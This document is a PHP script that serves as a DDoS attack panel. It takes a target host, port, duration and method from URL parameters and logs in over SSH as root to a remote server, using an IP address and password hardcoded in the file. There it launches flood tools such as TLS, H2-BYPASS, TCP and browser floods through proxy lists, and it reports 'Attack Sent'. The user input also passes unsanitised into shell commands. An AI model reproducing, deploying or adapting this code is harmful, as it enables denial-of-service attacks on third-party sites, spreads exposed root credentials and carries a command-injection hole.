<?php
error_reporting(E_ALL);
ini_set('display_errors', '1');

if(isset($_GET['host'], $_GET['port'], $_GET['time'], $_GET['method'], $_GET['key'])) {
    $host = $_GET['host'];
    $port = $_GET['port'];
    $time = $_GET['time'];
    $method = $_GET['method'];
    $key = $_GET['key'];

    $username = 'root';
    $ip = '172.232.234.61';
    $ports = '22';
    $password = 'Jancuk123@Asu';

    $allowedKeys = ['starpez'];

    if(!in_array($key, $allowedKeys)) {
        die("Invalid Key");
    }

    switch ($method) {
        case 'TLS':
            $command = "cd /var/www/html/test/ && screen -dm node TLS $host $time 8 2 proxy.txt";
            break;
		case 'MIX':
            $command = "cd /var/www/html/test/ && screen -dm ./MIX -target $host -proxy proxy.txt -time $time -cf";
            break;
		case 'H2BOT':
            $command = "cd /var/www/html/test/ && screen -dm node H2-BOT $host $time 8 2 proxy.txt";
            break;
		case 'H2FAST':
            $command = "cd /var/www/html/test/ && screen -dm node H2-FAST $host $time";
            break;
        case 'BROWSER':
            $command = "cd /var/www/html/test/ && screen -dm node BROWSER $host $time 2 1 3";
            break;
        case 'NET':
            $command = "cd /var/www/html/test/ && screen -dm node NET GET $host $time 2 8 proxy.txt --query 1 --bfm true --httpver 'http/1.1' --referer %RAND% --ua 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Mobile Safari/537.36' --ratelimit true";
            break;
		case 'H2BYPASS':
            $command = "cd /var/www/html/test/ && screen -dm node H2-BYPASS $host $time 8 2 proxy.txt";
            break;
		case 'TCP':
            $command = "cd /var/www/html/test/ && screen -dm ./TCP $host $port 2 $time";
            break;
        case 'TCPSSH':
            $command = "cd /var/www/html/test/ && screen -dm node TCPSSH $host $port root $time";
            break;
        default:
            die("Unknown method");
    }

    if(!function_exists("ssh2_connect")) {
        die("function ssh2_connect doesn't exist");
    }

    if(!($con = ssh2_connect($ip, $ports))){
        die("Invalid Vps Ip Or Vps Port.");
    }

    if(!ssh2_auth_password($con, $username, $password)) {
        die("Invalid Vps Password Or Username.");
    }

    $shell = ssh2_shell($con, 'vt100', null, 80, 40, SSH2_TERM_UNIT_CHARS);
    if(!$shell) {
        die("Unable to establish shell.");
    }

    fwrite($shell, $command . PHP_EOL);
    sleep(2);
    $data = '';
    while($buffer = fread($shell, 4096)) {
        $data .= $buffer;
    }
    fclose($shell);

    if(empty($data)) {
        echo "No output received.";
    } else {
        echo "Attack Sent To $host using $method Methods";
    }
} else {
    echo "The contents of his Parameter are like this: http://$ip/?host=&port=&time=&method=&key=";
}
?>